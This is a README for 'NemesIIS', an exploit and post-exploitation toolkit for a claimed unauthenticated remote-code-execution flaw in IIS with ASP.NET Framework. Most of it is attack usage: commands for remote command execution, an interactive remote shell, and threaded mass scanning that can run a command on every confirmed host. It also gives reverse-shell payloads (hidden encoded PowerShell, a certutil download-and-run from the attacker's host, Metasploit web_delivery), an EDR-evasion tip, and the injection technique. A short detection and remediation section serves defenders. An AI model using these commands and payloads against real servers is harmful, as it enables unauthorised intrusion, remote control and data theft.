# NemesIIS — CVE-2026-142748

**Unauthenticated RCE in IIS + ASP.NET Framework**

![Python](https://img.shields.io/badge/python-3.8%2B-blue)
![Platform](https://img.shields.io/badge/platform-Windows%20%7C%20IIS%2010.0-lightgrey)
![Dependencies](https://img.shields.io/badge/dependencies-none-brightgreen)
![Author](https://img.shields.io/badge/author-luscious-purple)

A proof-of-concept exploit and post-exploitation toolkit for **CVE-2026-142748**, an
unauthenticated remote code execution vulnerability affecting Microsoft IIS with
ASP.NET Framework.

```

⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⡀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣾⠙⠻⢶⣄⡀⠀⠀⠀⢀⣤⠶⠛⠛⡇⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢹⣇⠀⠀⣙⣿⣦⣤⣴⣿⣁⠀⠀⣸⠇⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⣡⣾⣿⣿⣿⣿⣿⣿⣿⣷⣌⠋⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣴⣿⣷⣄⡈⢻⣿⡟⢁⣠⣾⣿⣦⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢹⣿⣿⣿⣿⠘⣿⠃⣿⣿⣿⣿⡏⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⠀⠈⠛⣰⠿⣆⠛⠁⠀⡀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣼⣿⣦⠀⠘⠛⠋⠀⣴⣿⠁⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⣤⣶⣾⣿⣿⣿⣿⡇⠀⠀⠀⢸⣿⣏⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⣠⣶⣿⣿⣿⣿⣿⣿⣿⣿⠿⠿⠀⠀⠀⠾⢿⣿⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⣠⣿⣿⣿⣿⣿⣿⡿⠟⠋⣁⣠⣤⣤⡶⠶⠶⣤⣄⠈⠀⠀⠀⠀⠀⠀
⠀⠀⠀⢰⣿⣿⣮⣉⣉⣉⣤⣴⣶⣿⣿⣋⡥⠄⠀⠀⠀⠀⠉⢻⣄⠀⠀⠀⠀⠀
⠀⠀⠀⠸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣟⣋⣁⣤⣀⣀⣤⣤⣤⣤⣄⣿⡄⠀⠀⠀⠀
⠀⠀⠀⠀⠙⠿⣿⣿⣿⣿⣿⣿⣿⡿⠿⠛⠋⠉⠁⠀⠀⠀⠀⠈⠛⠃⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠉⠉⠉⠉⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀

  NemesIIS  -  CVE-2026-142748 Exploit
  IIS + ASP.NET Framework unauthenticated RCE
  author  :  luscious
  version :  2.0.0

```

---

## ⚠️ Disclaimer

> **This tool is provided for authorized security testing only.**
>
> Use it only against systems you own, or for which you have explicit, written
> permission to test (signed engagement scope, bug bounty program, lab range, CTF).
> Unauthorized access to computer systems is illegal and punishable by law.
> You are solely responsible for any legal consequences of misuse.

---

## Table of contents

- [Features](#features)
- [Requirements](#requirements)
- [Installation](#installation)
- [Quick start](#quick-start)
- [Commands](#commands)
- [Global options](#global-options)
- [Interactive shell](#interactive-shell)
- [Reverse shell](#reverse-shell)
- [Mass scanning](#mass-scanning)
- [How it works](#how-it-works)
- [Detection and remediation](#detection-and-remediation)
- [Troubleshooting](#troubleshooting)
- [Exit codes](#exit-codes)
- [Author](#author)
- [License](#license)

---

## Features

- **`check`** — non-destructive vulnerability verification using a marker payload
  (no command execution, no side effects).
- **`exec`** — run a single command and return its stdout/stderr.
- **`shell`** — interactive pseudo-shell on the target with `cd` persistence,
  builtin menu, and local command escape.
- **`mass`** — threaded multi-host scanning with per-host verdicts and a results file.
- **`revshell`** — reverse-shell payload builder (encoded PowerShell, staged exe, or
  Metasploit `web_delivery`) that can be fired through the exploit channel directly.
- **Three delivery techniques** — `universal` (no existing page required),
  `page` (VulnCheck style), `page-cookieless` (recommended).
- **Automatic diagnostics** — maps IIS status codes and module names to a concrete
  explanation instead of a bare "failed".
- **Catch-all detection** — flags hosts that return an identical body for every
  path (maintenance / placeholder pages) so they are not reported as candidates.
- **Zero dependencies** — Python standard library only.

---

## Requirements

| | |
|---|---|
| **Python** | 3.8 or newer |
| **Dependencies** | none (standard library only) |
| **OS** | any (Kali, Debian, macOS, Windows) |
| **Target** | Microsoft IIS + ASP.NET Framework (see [References](#references)) |

---

## Installation

```bash
git clone https://github.com/<your-user>/<your-repo>.git
cd <your-repo>
chmod +x IISdead.py
python3 IISdead.py --version
```

Optional — put a candidate list next to the script to tune the WinSxS landing page
search (`winsxs.txt`, one directory name per line, `#` comments allowed):

```bash
cat > winsxs.txt <<'EOF'
x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515
amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f
EOF
```

---

## Quick start

```bash
# 1. Verify the target (no command execution)
python3 IISdead.py check --target http://192.0.2.10

# 2. Drop straight into an interactive shell when it is vulnerable
python3 IISdead.py check --target http://192.0.2.10 --shell

# 3. Run one command
python3 IISdead.py exec --target http://192.0.2.10 --cmd "whoami /all"

# 4. Scan a list of hosts
python3 IISdead.py mass -f hosts.txt -t 10

# 5. Get a reverse shell
python3 IISdead.py revshell --lhost 10.10.14.5 --lport 4444
```

---

## Commands

### `check` — verify the vulnerability

Sends a marker payload and looks for `NEMESIIS-RCE:<token>:<hostname>` in the
response. **Nothing is executed.** The random per-request token makes the result
unspoofable.

```bash
python3 IISdead.py check --target http://192.0.2.10
python3 IISdead.py check --target http://192.0.2.10 --shell
python3 IISdead.py check --target https://192.0.2.10 --technique page-cookieless --page /v.aspx
```

| Option | Description |
|---|---|
| `--shell` | Enter the interactive shell immediately on a hit |
| `--no-shell` | Never prompt to open a shell |
| `--read-retries N` / `--read-delay SEC` | Read-back retries used by `--shell` |

### `exec` — run a command

```bash
python3 IISdead.py exec --target http://192.0.2.10 --cmd "whoami /all"
python3 IISdead.py exec --target http://192.0.2.10 --cmd "ipconfig /all" --read-retries 5
```

| Option | Description |
|---|---|
| `--cmd "..."` | **Required.** Command to execute (wrapped in `cmd /c`) |
| `--read-retries N` | Output read-back retries (default 3) |
| `--read-delay SEC` | Delay between read-backs (default 0.5) |

Each command costs two HTTP requests (spawn + read), i.e. two dynamic compilations.
For interactive work use `shell`.

### `shell` — interactive shell

```bash
python3 IISdead.py shell --target http://192.0.2.10
python3 IISdead.py shell --target http://192.0.2.10 --cwd C:\Windows\Temp
python3 IISdead.py shell --target http://192.0.2.10 --skip-check
```

| Option | Description |
|---|---|
| `--cwd DIR` | Initial remote working directory |
| `--skip-check` | Skip the vulnerability check before opening the shell |

### Mass scanning

The `mass` command (alias: `scan`) probes many hosts at once.

```bash
python3 IISdead.py mass -f hosts.txt -t 10
python3 IISdead.py mass --targets 10.0.0.5,10.0.0.6,10.0.0.7
python3 IISdead.py mass -f hosts.txt -t 20 --scheme https --max-candidates 2
python3 IISdead.py mass -f hosts.txt -t 20 --cmd "whoami"
```

Alias: `scan`.

| Option | Description |
|---|---|
| `-f, --file PATH` | Targets, one per line (host, host:port or URL; `#` comments) |
| `--targets LIST` | Comma/space separated targets (repeatable) |
| `-t, --threads N` | Concurrent workers (default 10, capped at 50) |
| `--scheme http\|https` | Scheme added to bare hosts (default `http`) |
| `--max-candidates N` | Try only the first N WinSxS candidates per host |
| `--vuln-file PATH` | Write hits here — `target<TAB>hostname` (default `vuln_hosts.txt`) |
| `--cmd "..."` | Run this command on every confirmed host afterwards |

Exit code is `0` when at least one host is vulnerable, `1` otherwise:

```bash
python3 IISdead.py mass -f hosts.txt -t 10 && cat vuln_hosts.txt
```

### `revshell` — reverse shell builder

```bash
python3 IISdead.py revshell --lhost 10.10.14.5 --lport 4444
python3 IISdead.py revshell --lhost 10.10.14.5 --fire --target http://192.0.2.10
python3 IISdead.py revshell --lhost 10.10.14.5 --style certutil
python3 IISdead.py revshell --lhost 10.10.14.5 --style msf
```

| Option | Description |
|---|---|
| `--lhost HOST` | **Required.** IP/host the target connects back to |
| `--lport PORT` | Listener port (default 4444) |
| `--style b64\|certutil\|msf` | `b64` encoded PowerShell (default), staged exe, Metasploit |
| `--http-port PORT` | Staging HTTP port for `--style certutil` (default 8000) |
| `--fire` | Send the payload line through the exploit channel now |

See [Reverse shell](#reverse-shell).

### `help` — option menu

```bash
python3 IISdead.py help           # full menu
python3 IISdead.py help shell     # one command
python3 IISdead.py --version
```

---

## Global options

All commands accept these:

| Option | Default | Description |
|---|---|---|
| `--target URL` | — | Target site, e.g. `http://192.0.2.10` (**required** except `mass`/`revshell`/`help`) |
| `--technique NAME` | `universal` | `universal` \| `page` \| `page-cookieless` |
| `--page PATH` | — | Existing VB page for the `page*` techniques, e.g. `/v.aspx` |
| `--page-path REL` | — | Relative page path for `universal` |
| `--winsxs DIR` | — | WinSxS directory name (repeatable; skips `winsxs.txt`) |
| `--winsxs-file PATH` | `winsxs.txt` | Custom candidate list |
| `--base-path PATH` | `/` | Virtual directory for sub-applications (`/owa`, `/site`) |
| `--nonce HEX8` | random | Fixed 8-char hex nonce |
| `--max-segment N` | `260` | http.sys `UrlSegmentMaxLength` |
| `--dots N` | `8` | Number of `...` segments (raise for deep webroots) |
| `--timeout SEC` | `15.0` | Socket timeout |
| `--verify-tls` | off | Verify TLS certificates (off accepts self-signed) |
| `--proxy host:port` | — | HTTP proxy (HTTPS via `CONNECT`) |
| `--verbose` | off | Dump raw responses |
| `--dry-run` | off | Print request paths, send nothing |
| `--stop-on-first` | off | Stop after the first candidate fails |
| `--output FILE` | — | Copy the transcript to a file |
| `--no-banner` | off | Hide the banner |
| `--art STYLE` | `braille` | Banner art style: `braille` (auto-falls back to `ascii`) or `ascii` |
| `--no-color` | off | Disable ANSI colors (also honours `NO_COLOR`) |
| `--quiet` | off | Suppress `[*]` chatter |

### Techniques

| Technique | Needs an existing page | Notes |
|---|---|---|
| `universal` | no | Uses the ASP.NET `aspnet_webadmin` page inside `C:\Windows\WinSxS`. Default. |
| `page` | yes (`--page /v.aspx`) | VulnCheck style. Bounded by `maxUrlLength`. |
| `page-cookieless` | yes (`--page /v.aspx`) | Existing VB page + cookieless session. Recommended when a suitable page exists. |

---

## Interactive shell

```
iis[.]> whoami
iis apppool\defaultapppool
iis[.]> cd C:\Windows\Temp
[*] cwd -> C:\Windows\Temp
iis[C:\Windows\Temp]> dir
```

| Builtin | Description |
|---|---|
| `help`, `?`, `menu` | Shell menu |
| `exit`, `quit`, `q`, `bye` | Leave the shell |
| `clear`, `cls` | Clear the screen |
| `pwd` | Show the remote working directory |
| `cd [dir]` | Change remote directory (`cd` persists between commands) |
| `sysinfo` | `whoami /all`, `hostname`, `ver`, `ipconfig /all`, `net user`, `net localgroup administrators` |
| `banner` | Reprint the banner |
| `!<cmd>` | Run a command on **this** machine |
| anything else | Run on the target through IIS |

Notes:

- The remote shell is **`cmd.exe`** — use `dir`, `type`, `where`, not `ls`/`cat`.
- The identity is the application pool account (typically `iis apppool\defaultapppool`).
- Commands are sent in a header, so they must be ASCII and single-line.
- History is written to `~/.nemesiis_history`.

---

## Reverse shell

```bash
# 1. Listener
nc -lvnp 4444

# 2. Build + fire (encoded PowerShell, one ASCII token)
python3 IISdead.py revshell --lhost 10.10.14.5 --lport 4444 --fire \
        --target http://192.0.2.10
```

Or paste the printed payload line into the `iis[...]>` prompt.

| Style | Payload |
|---|---|
| `b64` (default) | `start /b powershell -nop -ep bypass -w hidden -enc <base64>` |
| `certutil` | `msfvenom` exe staged over HTTP: `certutil -urlcache -split -f http://LHOST:PORT/s.exe %TEMP%\s.exe & start /b %TEMP%\s.exe` |
| `msf` | Metasploit `web_delivery` one-liner (meterpreter) |

**`LHOST` must be reachable from the target.** If you are behind NAT, tunnel first:

```bash
ngrok tcp 4444        # then --lhost <id>.tcp.ngrok.io --lport <assigned>
```

`start /b` matters: the spawn payload calls `Process.WaitForExit()`, so a foreground
`powershell` would block the IIS request until the shell exits.

---

## How it works

1. **Landing page.** The Windows side-by-side store ships an ASP.NET Web Admin page
   (`.../aspnet_webadmin.../default.aspx`) that is a VB.NET page and is compilable
   by any ASP.NET Framework application on the host.

2. **Path traversal to it.** A path is constructed as
   `/<base>/(X(A))/<payload>/.../.../<winsxs page>/<pad>/..?\..\..?x` such that
   `Request.Path` collapses to `/` (bypassing the colon validation and the
   `maxUrlLength` limit) while `PathInfo`'s own reduction throws — *after* the
   page has been compiled and instantiated.

3. **Source injection.** The injected path segment is VB.NET source. ASP.NET
   compiles the requested `.aspx` together with that segment; the `#If P=0 / #Const P=1`
   trick makes the same text compile both as a top-level page body and as the class
   that carries `Shared Sub New`, which executes when the type is instantiated.

4. **Primitives.**
   - `check` — writes `NEMESIIS-RCE:<token>:<MachineName>` to the response.
   - `spawn` — `Process.Start("cmd", <X-C header>)` with `UseShellExecute=False`,
     `WaitForExit()`.
   - `read` — `Response.WriteFile(%TEMP%\o)` and `%TEMP%\e` and flushes
     (`r.End`, otherwise the exception discards the buffer).

5. **One command = two requests.** The spawn request runs the command with stdout
   and stderr redirected to two separate `%TEMP%` files (no `2>&1`, which trips
   several EDR signatures), then appends an end marker. The read request returns
   the files. Stdout is everything before the marker.

6. **Diagnostics.** `check` maps the observed status/module to a cause:

   | Observation | Meaning |
   |---|---|
   | `IpRestrictionModule` | Source IP not on the allowlist |
   | `RequestFilteringModule` | requestFiltering rules rejected the URL |
   | `UrlAuthorizationModule` | `web.config` authorization rules |
   | `302` to login | Authentication required before compilation |
   | `400` | targetFramework ≥ 4.6.2 (legacy path handling off) or wrong stack |
   | `404` | WinSxS directory name mismatch — pin it with `--winsxs` |
   | `500` | Page parsed, compilation/execution failed (patched?) |
   | identical body on every candidate | Catch-all / maintenance page — not an ASP.NET app |

---

## Detection and remediation

**For defenders and asset owners.**

*Remediation*

- Apply the vendor security update for **CVE-2026-142748** on every IIS host.
- Ensure ASP.NET applications run with `targetFramework` **≥ 4.6.2** so legacy path
  handling (which normalises `...` to `..`) is disabled.
- Add IIS request-filtering rules (deny URL sequences) and WAF signatures covering
  the cookieless-session segment and over-long traversal patterns.
- Run application pools under least privilege; block outbound connections from web
  servers that do not need them.

*Detection*

- Requests containing `/(X(A))/`, long `..`/`...` chains, or an encoded payload
  segment in the URL path.
- Unusual request headers carrying shell commands or tokens.
- `cmd.exe` / `powershell.exe` spawned as a child of `w3wp.exe`.
- Newly created `%TEMP%\o` and `%TEMP%\e` files owned by the app pool identity.
- Outbound TCP from `w3wp.exe` to the internet on non-standard ports.

> Validate any indicator against the official vendor advisory before relying on it.

---

## Troubleshooting

| Symptom | Cause / fix |
|---|---|
| `none of the N landing candidates reached compilation` | Wrong WinSxS name — enumerate on the target with `dir C:\Windows\WinSxS\*aspnet_webadmin*` and pass `--winsxs` |
| `every candidate returned the SAME N-byte body` | Catch-all / maintenance page. Not exploitable on that vhost — skip the host |
| `connect ... :80 timed out` | Port 80 closed. The host is HTTPS-only — use `--scheme https` (mass) or `https://` |
| `503 IP Literal Host Name` | Azure App Service/Front Door behind the IP — supply the tenant hostname, not the bare IP |
| `404` on every candidate | Traversal did not land; check `--winsxs`, `--dots`, `--base-path` |
| `400` on every candidate | Legacy path handling disabled (targetFramework ≥ 4.6.2) or different stack |
| `command executed but output wasn't read back` | `%TEMP%` unwritable, app pool recycling, or an EDR blocked the command line |
| Payload line ignored / truncated | Command must be ASCII and single-line (it is sent as a header) |
| `--technique page` errors | `--page /existing.aspx` is required for `page` and `page-cookieless` |
| Sub-application target (OWA, SharePoint) | Pass `--base-path /owa` |

---

## Exit codes

| Code | Meaning |
|---|---|
| `0` | Success — vulnerability confirmed / command executed / hosts found |
| `1` | Not vulnerable, no hosts found, or a network/system error |
| `130` | Interrupted (Ctrl-C) |

---

## Author

**luscious**

- Repository: `https://github.com/<your-user>/<your-repo>`

Contributions, corrections and additional WinSxS candidate names are welcome.

---

## License

No license file has been added yet. Add a `LICENSE` file (MIT or BSD-2-Clause are
common for security research tooling) and reference it here before publishing.

---

## References

- CVE-2026-142748 — Microsoft IIS / ASP.NET Framework unauthenticated RCE
- Microsoft Security Response Center advisory (check the official CVE record for
  affected versions and patch guidance)

> Always verify the vulnerability against the official advisory. This repository is
> a proof of concept, not a substitute for vendor documentation.
